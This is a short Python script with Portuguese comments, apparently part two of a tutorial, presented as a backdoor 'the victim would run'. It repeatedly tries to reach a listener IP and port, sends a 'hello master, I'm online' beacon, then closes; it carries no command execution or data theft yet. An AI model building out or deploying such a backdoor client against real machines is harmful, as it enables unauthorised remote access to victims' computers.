"""
Parte 2: O Backdoor (Client/Victim)

Este é o script que, teoricamente, a vítima executaria.
Salve como backdoor.py.
"""

import socket
import time


class Backdoor:
    def __init__(self, ip, port):
        self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.ip = ip
        self.port = port

    def connect(self):
        # Tenta conectar até conseguir (Lógica de Persistência Básica)
        while True:
            try:
                print(f"[*] Tentando conectar a {self.ip}:{self.port}...")
                self.connection.connect((self.ip, self.port))
                print("[+] Conectado ao servidor!")

                # Envia sinal de vida
                self.connection.send(b"Ola Mestre, estou online.")
                break  # Sai do loop se conectar
            except ConnectionRefusedError:
                # Se o servidor não estiver rodando, espera 5s e tenta de novo
                time.sleep(5)
            except Exception as e:
                print(f"[-] Erro: {e}")
                break

    def run(self):
        # Mantém vivo por enquanto
        self.connect()
        self.connection.close()


if __name__ == "__main__":
    # Coloque o IP do SEU computador (Listener). Use 127.0.0.1 para teste local.
    my_backdoor = Backdoor("127.0.0.1", 4444)
    my_backdoor.run()